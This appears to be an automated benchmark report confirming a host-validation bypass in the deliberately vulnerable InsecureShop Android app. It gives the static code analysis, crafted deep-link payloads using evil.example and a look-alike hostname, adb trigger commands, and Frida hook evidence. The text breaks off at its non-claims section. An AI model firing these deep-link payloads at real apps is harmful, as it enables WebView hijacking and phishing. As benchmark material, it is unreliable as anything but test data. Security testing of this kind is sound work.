# WT-007 Dynamic Benchmark Report — Weak Host Validation Bypass

- **Run ID**: `run_20261231T023752Z_9282101e`
- **Benchmark**: WT-007 / KVI-003 — Weak Host Validation via Full-URL Suffix Check
- **Target package**: `com.insecureshop`
- **Target APK**: `InsecureShop.apk`
- **APK SHA256**: `a83298ae4a37fcab8101e8b41e513dd2199af71a94ea537d556a318e07d4d1bd`
- **Device**: Pixel 4 XL (`9B071FFBA005TL`), Android 13
- **Run status**: `completed`
- **Report generated (UTC)**: 2026-12-31T02:47:33.334182+00:00

## 1. Final assessment

Both bypass probes satisfied the declared acceptance criteria: the same complete, non-null attacker-controlled URL reached `WebView.loadUrl` from `WebViewActivity.onCreate` through the `/webview` deep-link branch.

```yaml
expected_status: VULNERABLE
static_status: CONFIRMED
dynamic_status: CONFIRMED_SUFFIX_BYPASS_URL_LOAD
```

This is the WT-007 assessment only. The original Ground Truth draft was not edited and WT-007 was not registered in `benchmark.yaml` during this run.

## 2. Target and environment verification

| Item | Observed | Result |
|---|---|---|
| APK SHA256 (before) | `a83298ae4a37fcab8101e8b41e513dd2199af71a94ea537d556a318e07d4d1bd` | PASS |
| APK SHA256 (after) | `a83298ae4a37fcab8101e8b41e513dd2199af71a94ea537d556a318e07d4d1bd` | PASS |
| ASC summary SHA256 | `a83298ae4a37fcab8101e8b41e513dd2199af71a94ea537d556a318e07d4d1bd` | PASS |
| Package (ASC + Manifest + installed) | `com.insecureshop` / `com.insecureshop` / installed=True | PASS |
| targetSdk / minSdk | 29 / 16 | observed |
| Device serial | `9B071FFBA005TL` | observed |
| Device model / Android | Pixel 4 XL / Android 13 | observed |
| Installed package path | `package:/data/app/~~6WR_APTehAnYY8xpNLITpw==/com.insecureshop-4lax28e-4HkX1y_PD8yokg==/base.apk` | observed |

APK was not modified. Target package/device were verified before probes; the APK SHA256 was re-checked after probes.

## 3. Static logic confirmation

`com.insecureshop.WebViewActivity.onCreate(Landroid/os/Bundle;)V` was reviewed in ASC source and Dalvik disassembly:

- Manifest: `WebViewActivity` declares a `VIEW`/`DEFAULT`/`BROWSABLE` intent-filter with `scheme=insecureshop` and `host=com.insecureshop`; `targetSdk=29`; no component permission. Reachability: `PUBLIC_BY_LEGACY_INTENT_FILTER_DEFAULT` (ADB trigger success is not itself external reachability proof).
- `/webview` branch reads `Intent.getData()` and `Uri.getQueryParameter("url")` (offset 390).
- Offset 418 loads the literal `insecureshopapp.com`; offset 422 calls `StringsKt.endsWith$default(url, "insecureshopapp.com", false, 2, null)` on the complete URL string, not on `Uri.host`. The third argument is `false` (case-sensitive).
- Offset 430 branches on the endsWith result. On true, offsets 434-468 re-read `getQueryParameter("url")` and assign it to v6. On false, v6 remains null.
- Offset 472 checks v6 for null; offset 476 calls `finish()` only on the null path; offset 482 calls `WebView.loadUrl(v6)` on both paths (no return after `finish()`).
- There is no `Uri.getHost()` call and no scheme/host allowlist beyond the suffix test.

Static facts artifact: `static/asc/raw/disassemble_WebViewActivity_onCreate.json`; source: `static/asc/raw/source_com_insecureshop_WebViewActivity.json`.

## 4. Probe definitions

Each probe used a unique nonce and an independent trigger, Frida session, hook installation, and evidence artifact set.

| Probe | Nonce | Inner URL (original) | URL-encoded value | Outer Deep Link |
|---|---|---|---|---|
| P | `wt007-p-d3e96496` | `https://www.insecureshopapp.com/wt007-p-d3e96496/insecureshopapp.com` | `https%3A%2F%2Fwww.insecureshopapp.com%2Fwt007-p-d3e96496%2Finsecureshopapp.com` | `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fwww.insecureshopapp.com%2Fwt007-p-d3e96496%2Finsecureshopapp.com` |
| N | `wt007-n-57f87a26` | `https://evil.example/wt007-n-57f87a26/` | `https%3A%2F%2Fevil.example%2Fwt007-n-57f87a26%2F` | `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-n-57f87a26%2F` |
| B1 | `wt007-b1-61d80cea` | `https://evil.example/wt007-b1-61d80cea/insecureshopapp.com` | `https%3A%2F%2Fevil.example%2Fwt007-b1-61d80cea%2Finsecureshopapp.com` | `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-b1-61d80cea%2Finsecureshopapp.com` |
| B2 | `wt007-b2-1789477e` | `https://evil-wt007-b2-1789477e-insecureshopapp.com` | `https%3A%2F%2Fevil-wt007-b2-1789477e-insecureshopapp.com` | `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil-wt007-b2-1789477e-insecureshopapp.com` |

## 5. Execution results

| Probe | Trigger | Host | Suffix result | Non-null Sink | Result |
|---|---|---|---|---|---|
| P | success (VIEW /webview; Status: ok) [observed] | `www.insecureshopapp.com` (static) | true (static) | yes — exact non-null URL [observed] | **POSITIVE_CONTROL_PASS** |
| N | success (VIEW /webview; Status: ok) [observed] | `evil.example` (static) | false (static) | no — loadUrl arg null [observed] | **NEGATIVE_CONTROL_PASS** |
| B1 | success (VIEW /webview; Status: ok) [observed] | `evil.example` (static) | true (static) | yes — exact non-null URL [observed] | **CONFIRMED_SUFFIX_BYPASS_URL_LOAD** |
| B2 | success (VIEW /webview; Status: ok) [observed] | `evil-wt007-b2-1789477e-insecureshopapp.com` (static) | true (static) | yes — exact non-null URL [observed] | **CONFIRMED_SUFFIX_BYPASS_URL_LOAD** |

Legend: `[observed]` values come from Session/Trigger and Frida hook artifacts; `(static)` host and suffix values are derived by parsing the complete inner URL string and were not directly observed by Frida. The target does not call `Uri.getHost()`, and `StringsKt.endsWith$default` is not in the approved hook templates.

## 6. Per-probe evidence

### Probe P — Positive Control

- Probe ID: `probe_P`; nonce: `wt007-p-d3e96496`
- Inner URL: `https://www.insecureshopapp.com/wt007-p-d3e96496/insecureshopapp.com`
- Outer Deep Link: `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fwww.insecureshopapp.com%2Fwt007-p-d3e96496%2Finsecureshopapp.com`
- Trigger: success (exit 0); `Starting: Intent { act=android.intent.action.VIEW dat=insecureshop://com.insecureshop/... cmp=com.insecureshop/.WebViewActivity } | Status: ok | LaunchState: UNKNOWN (0) | Activity: com.insecureshop/.WebViewActivity | WaitTime: 3013 | Complete`
- Trigger command (Session/Trigger CLI): `python3 src/android_appsec/cli.py trigger --runs-root runs --run-id run_20261231T023752Z_9282101e --device-serial 9B071FFBA005TL --session-id session_fed4596e79046694 --lease-token <redacted> --fencing-token <lease_fencing_token> --package com.insecureshop --spec-json '{"type": "deeplink", "value": "insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fwww.insecureshopapp.com%2Fwt007-p-d3e96496%2Finsecureshopapp.com", "activity": "com.insecureshop.WebViewActivity", "allowed_schemes": ["insecureshop"]}'`
- Trigger command (ADB equivalent): `adb -s 9B071FFBA005TL shell am start -W -a android.intent.action.VIEW -d 'insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fwww.insecureshopapp.com%2Fwt007-p-d3e96496%2Finsecureshopapp.com' -n com.insecureshop/com.insecureshop.WebViewActivity`
- Session: `session_fed4596e79046694`; Frida session: `5607bb1d-4c7a-40a8-9dea-27f0fab8cbde`; PID: `32135`; thread: `32135`
- Static host: `www.insecureshopapp.com`; static suffix result: `true`
- Runtime branch inference: `ACCEPTED` — Accepted branch inferred from the second Uri.getQueryParameter('url') read inside the if-block (WebViewActivity.kt:38) and the identical non-null URL at loadUrl; endsWith itself was not hooked.
- H04 `Intent.getData()`: `runtime/probes/probe_P_attempt_0.json` → `hook_hits[2]`; retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fwww.insecureshopapp.com%2Fwt007-p-d3e96496%2Finsecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:31)`
- H04 `Uri.getQueryParameter("url")`: `runtime/probes/probe_P_attempt_0.json` → `hook_hits[4]`; args `['url']`; retval `https://www.insecureshopapp.com/wt007-p-d3e96496/insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37)`
- Accepted-branch re-read (inside `if`): `runtime/probes/probe_P_attempt_0.json` → `hook_hits[6]`; retval `https://www.insecureshopapp.com/wt007-p-d3e96496/insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:38)`
- All H04 source events:
  - `hook_hits[2]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fwww.insecureshopapp.com%2Fwt007-p-d3e96496%2Finsecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:31); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[3]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fwww.insecureshopapp.com%2Fwt007-p-d3e96496%2Finsecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[4]` `android.net.Uri.getQueryParameter(java.lang.String)` args `['url']` retval `https://www.insecureshopapp.com/wt007-p-d3e96496/insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[5]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fwww.insecureshopapp.com%2Fwt007-p-d3e96496%2Finsecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:38); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[6]` `android.net.Uri.getQueryParameter(java.lang.String)` args `['url']` retval `https://www.insecureshopapp.com/wt007-p-d3e96496/insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:38); at android.app.Activity.performCreate(Activity.java:8290)`
- H03 `WebView.loadUrl(String)`: `runtime/probes/probe_P_attempt_0.json` → `hook_hits[7]`; args `['https://www.insecureshopapp.com/wt007-p-d3e96496/insecureshopapp.com']`; frames: `at android.webkit.WebView.loadUrl(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:45)`
- H03 sink call stack (full, from `hook_hits[7]`):

```
java.lang.Exception
at android.webkit.WebView.loadUrl(Native Method)
at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:45)
at android.app.Activity.performCreate(Activity.java:8290)
at android.app.Activity.performCreate(Activity.java:8269)
at android.app.Instrumentation.callActivityOnCreate(Instrumentation.java:1384)
at android.app.ActivityThread.performLaunchActivity(ActivityThread.java:3657)
at android.app.ActivityThread.handleLaunchActivity(ActivityThread.java:3813)
at android.app.servertransaction.LaunchActivityItem.execute(LaunchActivityItem.java:101)
at android.app.servertransaction.TransactionExecutor.executeCallbacks(TransactionExecutor.java:135)
at android.app.servertransaction.TransactionExecutor.execute(TransactionExecutor.java:95)
at android.app.ActivityThread$H.handleMessage(ActivityThread.java:2308)
at android.os.Handler.dispatchMessage(Handler.java:106)
at android.os.Looper.loopOnce(Looper.java:201)
at android.os.Looper.loop(Looper.java:288)
at android.app.ActivityThread.main(ActivityThread.java:7898)
at java.lang.reflect.Method.invoke(Native Method)
at com.android.internal.os.RuntimeInit$MethodAndArgsCaller.run(RuntimeInit.java:548)
at com.android.internal.os.ZygoteInit.main(ZygoteInit.java:936)
```

- Conclusion: **POSITIVE_CONTROL_PASS**

### Probe N — Negative Control

- Probe ID: `probe_N`; nonce: `wt007-n-57f87a26`
- Inner URL: `https://evil.example/wt007-n-57f87a26/`
- Outer Deep Link: `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-n-57f87a26%2F`
- Trigger: success (exit 0); `Starting: Intent { act=android.intent.action.VIEW dat=insecureshop://com.insecureshop/... cmp=com.insecureshop/.WebViewActivity } | Status: ok | LaunchState: UNKNOWN (0) | Activity: com.insecureshop/.WebViewActivity | WaitTime: 70 | Complete`
- Trigger command (Session/Trigger CLI): `python3 src/android_appsec/cli.py trigger --runs-root runs --run-id run_20261231T023752Z_9282101e --device-serial 9B071FFBA005TL --session-id session_2628896aa68341bf --lease-token <redacted> --fencing-token <lease_fencing_token> --package com.insecureshop --spec-json '{"type": "deeplink", "value": "insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-n-57f87a26%2F", "activity": "com.insecureshop.WebViewActivity", "allowed_schemes": ["insecureshop"]}'`
- Trigger command (ADB equivalent): `adb -s 9B071FFBA005TL shell am start -W -a android.intent.action.VIEW -d 'insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-n-57f87a26%2F' -n com.insecureshop/com.insecureshop.WebViewActivity`
- Session: `session_2628896aa68341bf`; Frida session: `976033b8-8037-4b62-b48a-9a351ce37a10`; PID: `32135`; thread: `32135`
- Static host: `evil.example`; static suffix result: `false`
- Runtime branch inference: `REJECTED` — Rejected branch inferred from absence of the second query-parameter read and loadUrl(null); finish() at offset 476 is statically inferred because no return follows finish().
- H04 `Intent.getData()`: `runtime/probes/probe_N_attempt_0.json` → `hook_hits[2]`; retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-n-57f87a26%2F`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:31)`
- H04 `Uri.getQueryParameter("url")`: `runtime/probes/probe_N_attempt_0.json` → `hook_hits[4]`; args `['url']`; retval `https://evil.example/wt007-n-57f87a26/`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37)`
- All H04 source events:
  - `hook_hits[2]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-n-57f87a26%2F`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:31); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[3]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-n-57f87a26%2F`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[4]` `android.net.Uri.getQueryParameter(java.lang.String)` args `['url']` retval `https://evil.example/wt007-n-57f87a26/`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37); at android.app.Activity.performCreate(Activity.java:8290)`
- H03 `WebView.loadUrl(String)`: `runtime/probes/probe_N_attempt_0.json` → `hook_hits[5]`; args `['null']`; frames: `at android.webkit.WebView.loadUrl(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:45)`
- H03 sink call stack (full, from `hook_hits[5]`):

```
java.lang.Exception
at android.webkit.WebView.loadUrl(Native Method)
at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:45)
at android.app.Activity.performCreate(Activity.java:8290)
at android.app.Activity.performCreate(Activity.java:8269)
at android.app.Instrumentation.callActivityOnCreate(Instrumentation.java:1384)
at android.app.ActivityThread.performLaunchActivity(ActivityThread.java:3657)
at android.app.ActivityThread.handleLaunchActivity(ActivityThread.java:3813)
at android.app.servertransaction.LaunchActivityItem.execute(LaunchActivityItem.java:101)
at android.app.servertransaction.TransactionExecutor.executeCallbacks(TransactionExecutor.java:135)
at android.app.servertransaction.TransactionExecutor.execute(TransactionExecutor.java:95)
at android.app.ActivityThread$H.handleMessage(ActivityThread.java:2308)
at android.os.Handler.dispatchMessage(Handler.java:106)
at android.os.Looper.loopOnce(Looper.java:201)
at android.os.Looper.loop(Looper.java:288)
at android.app.ActivityThread.main(ActivityThread.java:7898)
at java.lang.reflect.Method.invoke(Native Method)
at com.android.internal.os.RuntimeInit$MethodAndArgsCaller.run(RuntimeInit.java:548)
at com.android.internal.os.ZygoteInit.main(ZygoteInit.java:936)
```

- Null behavior: H03 recorded args `['null']` (hook serialization of a null Java argument); no exception in trigger stdout/stderr; process identity unchanged; `finish()` is statically inferred at offset 476 before `loadUrl(null)` at offset 482.
- Conclusion: **NEGATIVE_CONTROL_PASS**

### Probe B1 — Path Suffix Bypass

- Probe ID: `probe_B1`; nonce: `wt007-b1-61d80cea`
- Inner URL: `https://evil.example/wt007-b1-61d80cea/insecureshopapp.com`
- Outer Deep Link: `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-b1-61d80cea%2Finsecureshopapp.com`
- Trigger: success (exit 0); `Starting: Intent { act=android.intent.action.VIEW dat=insecureshop://com.insecureshop/... cmp=com.insecureshop/.WebViewActivity } | Status: ok | LaunchState: UNKNOWN (0) | Activity: com.insecureshop/.WebViewActivity | WaitTime: 3014 | Complete`
- Trigger command (Session/Trigger CLI): `python3 src/android_appsec/cli.py trigger --runs-root runs --run-id run_20261231T023752Z_9282101e --device-serial 9B071FFBA005TL --session-id session_3f0b825ac652647f --lease-token <redacted> --fencing-token <lease_fencing_token> --package com.insecureshop --spec-json '{"type": "deeplink", "value": "insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-b1-61d80cea%2Finsecureshopapp.com", "activity": "com.insecureshop.WebViewActivity", "allowed_schemes": ["insecureshop"]}'`
- Trigger command (ADB equivalent): `adb -s 9B071FFBA005TL shell am start -W -a android.intent.action.VIEW -d 'insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-b1-61d80cea%2Finsecureshopapp.com' -n com.insecureshop/com.insecureshop.WebViewActivity`
- Session: `session_3f0b825ac652647f`; Frida session: `57d18635-f0b0-41c7-8c4e-9311a0610325`; PID: `32135`; thread: `32135`
- Static host: `evil.example`; static suffix result: `true`
- Runtime branch inference: `ACCEPTED` — Accepted branch inferred from the second Uri.getQueryParameter('url') read inside the if-block (WebViewActivity.kt:38) and the identical non-null URL at loadUrl; endsWith itself was not hooked.
- H04 `Intent.getData()`: `runtime/probes/probe_B1_attempt_0.json` → `hook_hits[2]`; retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-b1-61d80cea%2Finsecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:31)`
- H04 `Uri.getQueryParameter("url")`: `runtime/probes/probe_B1_attempt_0.json` → `hook_hits[4]`; args `['url']`; retval `https://evil.example/wt007-b1-61d80cea/insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37)`
- Accepted-branch re-read (inside `if`): `runtime/probes/probe_B1_attempt_0.json` → `hook_hits[6]`; retval `https://evil.example/wt007-b1-61d80cea/insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:38)`
- All H04 source events:
  - `hook_hits[2]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-b1-61d80cea%2Finsecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:31); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[3]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-b1-61d80cea%2Finsecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[4]` `android.net.Uri.getQueryParameter(java.lang.String)` args `['url']` retval `https://evil.example/wt007-b1-61d80cea/insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[5]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil.example%2Fwt007-b1-61d80cea%2Finsecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:38); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[6]` `android.net.Uri.getQueryParameter(java.lang.String)` args `['url']` retval `https://evil.example/wt007-b1-61d80cea/insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:38); at android.app.Activity.performCreate(Activity.java:8290)`
- H03 `WebView.loadUrl(String)`: `runtime/probes/probe_B1_attempt_0.json` → `hook_hits[7]`; args `['https://evil.example/wt007-b1-61d80cea/insecureshopapp.com']`; frames: `at android.webkit.WebView.loadUrl(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:45)`
- H03 sink call stack (full, from `hook_hits[7]`):

```
java.lang.Exception
at android.webkit.WebView.loadUrl(Native Method)
at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:45)
at android.app.Activity.performCreate(Activity.java:8290)
at android.app.Activity.performCreate(Activity.java:8269)
at android.app.Instrumentation.callActivityOnCreate(Instrumentation.java:1384)
at android.app.ActivityThread.performLaunchActivity(ActivityThread.java:3657)
at android.app.ActivityThread.handleLaunchActivity(ActivityThread.java:3813)
at android.app.servertransaction.LaunchActivityItem.execute(LaunchActivityItem.java:101)
at android.app.servertransaction.TransactionExecutor.executeCallbacks(TransactionExecutor.java:135)
at android.app.servertransaction.TransactionExecutor.execute(TransactionExecutor.java:95)
at android.app.ActivityThread$H.handleMessage(ActivityThread.java:2308)
at android.os.Handler.dispatchMessage(Handler.java:106)
at android.os.Looper.loopOnce(Looper.java:201)
at android.os.Looper.loop(Looper.java:288)
at android.app.ActivityThread.main(ActivityThread.java:7898)
at java.lang.reflect.Method.invoke(Native Method)
at com.android.internal.os.RuntimeInit$MethodAndArgsCaller.run(RuntimeInit.java:548)
at com.android.internal.os.ZygoteInit.main(ZygoteInit.java:936)
```

- Conclusion: **CONFIRMED_SUFFIX_BYPASS_URL_LOAD**

### Probe B2 — Host Name Suffix Bypass

- Probe ID: `probe_B2`; nonce: `wt007-b2-1789477e`
- Inner URL: `https://evil-wt007-b2-1789477e-insecureshopapp.com`
- Outer Deep Link: `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil-wt007-b2-1789477e-insecureshopapp.com`
- Trigger: success (exit 0); `Starting: Intent { act=android.intent.action.VIEW dat=insecureshop://com.insecureshop/... cmp=com.insecureshop/.WebViewActivity } | Status: ok | LaunchState: UNKNOWN (0) | Activity: com.insecureshop/.WebViewActivity | WaitTime: 3013 | Complete`
- Trigger command (Session/Trigger CLI): `python3 src/android_appsec/cli.py trigger --runs-root runs --run-id run_20261231T023752Z_9282101e --device-serial 9B071FFBA005TL --session-id session_581d5c5441cf961f --lease-token <redacted> --fencing-token <lease_fencing_token> --package com.insecureshop --spec-json '{"type": "deeplink", "value": "insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil-wt007-b2-1789477e-insecureshopapp.com", "activity": "com.insecureshop.WebViewActivity", "allowed_schemes": ["insecureshop"]}'`
- Trigger command (ADB equivalent): `adb -s 9B071FFBA005TL shell am start -W -a android.intent.action.VIEW -d 'insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil-wt007-b2-1789477e-insecureshopapp.com' -n com.insecureshop/com.insecureshop.WebViewActivity`
- Session: `session_581d5c5441cf961f`; Frida session: `cfb4db82-066e-4c0f-8d4f-863ba5d17fd2`; PID: `32135`; thread: `32135`
- Static host: `evil-wt007-b2-1789477e-insecureshopapp.com`; static suffix result: `true`
- Runtime branch inference: `ACCEPTED` — Accepted branch inferred from the second Uri.getQueryParameter('url') read inside the if-block (WebViewActivity.kt:38) and the identical non-null URL at loadUrl; endsWith itself was not hooked.
- H04 `Intent.getData()`: `runtime/probes/probe_B2_attempt_0.json` → `hook_hits[2]`; retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil-wt007-b2-1789477e-insecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:31)`
- H04 `Uri.getQueryParameter("url")`: `runtime/probes/probe_B2_attempt_0.json` → `hook_hits[4]`; args `['url']`; retval `https://evil-wt007-b2-1789477e-insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37)`
- Accepted-branch re-read (inside `if`): `runtime/probes/probe_B2_attempt_0.json` → `hook_hits[6]`; retval `https://evil-wt007-b2-1789477e-insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:38)`
- All H04 source events:
  - `hook_hits[2]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil-wt007-b2-1789477e-insecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:31); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[3]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil-wt007-b2-1789477e-insecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[4]` `android.net.Uri.getQueryParameter(java.lang.String)` args `['url']` retval `https://evil-wt007-b2-1789477e-insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:37); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[5]` `android.content.Intent.getData()` args `[]` retval `insecureshop://com.insecureshop/webview?url=https%3A%2F%2Fevil-wt007-b2-1789477e-insecureshopapp.com`; frames: `at android.content.Intent.getData(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:38); at android.app.Activity.performCreate(Activity.java:8290)`
  - `hook_hits[6]` `android.net.Uri.getQueryParameter(java.lang.String)` args `['url']` retval `https://evil-wt007-b2-1789477e-insecureshopapp.com`; frames: `at android.net.Uri.getQueryParameter(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:38); at android.app.Activity.performCreate(Activity.java:8290)`
- H03 `WebView.loadUrl(String)`: `runtime/probes/probe_B2_attempt_0.json` → `hook_hits[7]`; args `['https://evil-wt007-b2-1789477e-insecureshopapp.com']`; frames: `at android.webkit.WebView.loadUrl(Native Method); at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:45)`
- H03 sink call stack (full, from `hook_hits[7]`):

```
java.lang.Exception
at android.webkit.WebView.loadUrl(Native Method)
at com.insecureshop.WebViewActivity.onCreate(WebViewActivity.kt:45)
at android.app.Activity.performCreate(Activity.java:8290)
at android.app.Activity.performCreate(Activity.java:8269)
at android.app.Instrumentation.callActivityOnCreate(Instrumentation.java:1384)
at android.app.ActivityThread.performLaunchActivity(ActivityThread.java:3657)
at android.app.ActivityThread.handleLaunchActivity(ActivityThread.java:3813)
at android.app.servertransaction.LaunchActivityItem.execute(LaunchActivityItem.java:101)
at android.app.servertransaction.TransactionExecutor.executeCallbacks(TransactionExecutor.java:135)
at android.app.servertransaction.TransactionExecutor.execute(TransactionExecutor.java:95)
at android.app.ActivityThread$H.handleMessage(ActivityThread.java:2308)
at android.os.Handler.dispatchMessage(Handler.java:106)
at android.os.Looper.loopOnce(Looper.java:201)
at android.os.Looper.loop(Looper.java:288)
at android.app.ActivityThread.main(ActivityThread.java:7898)
at java.lang.reflect.Method.invoke(Native Method)
at com.android.internal.os.RuntimeInit$MethodAndArgsCaller.run(RuntimeInit.java:548)
at com.android.internal.os.ZygoteInit.main(ZygoteInit.java:936)
```

- Conclusion: **CONFIRMED_SUFFIX_BYPASS_URL_LOAD**

## 7. Source-to-sink correlation (B1 and B2)

| Check | B1 | B2 |
|---|---|---|
| Trigger success | PASS | PASS |
| Outer URI path `/webview` | PASS | PASS |
| H04 outer `Intent.getData()` observed | PASS | PASS |
| Decoded query parameter equals original inner URL | PASS | PASS |
| H04 `Uri.getQueryParameter` equals inner URL | PASS | PASS |
| Source frames include `WebViewActivity.onCreate` | PASS | PASS |
| Sink frames include `WebViewActivity.onCreate` | PASS | PASS |
| Same process/PID and thread | PASS | PASS |
| Process identity unchanged | PASS | PASS |
| Source timestamp <= sink timestamp | PASS | PASS |
| Events within probe execution window | PASS | PASS |
| Exact Source/Sink value equality | PASS | PASS |
| Non-null sink argument | PASS | PASS |

Both B1 and B2 satisfy the full acceptance chain: correct fixed APK/package, `/webview` route reached, H04 captured the complete decoded URL, the static host is untrusted, the full-string suffix check is statically true, H03 captured the identical non-null URL, the sink call stack includes `WebViewActivity.onCreate`, and source/sink events are associated with the same probe, run, device, process, and thread. No unrelated historical event was used. A root invocation ID is not required because the existing Frida MCP instrumentation does not provide one.

## 8. Impact scope and non-claims

Supported: incorrect host validation allows an attacker-controlled URL with an untrusted actual host to pass the intended `insecureshopapp.com` suffix check and enter `WebView.loadUrl`.

Not proven or claimed by this run:
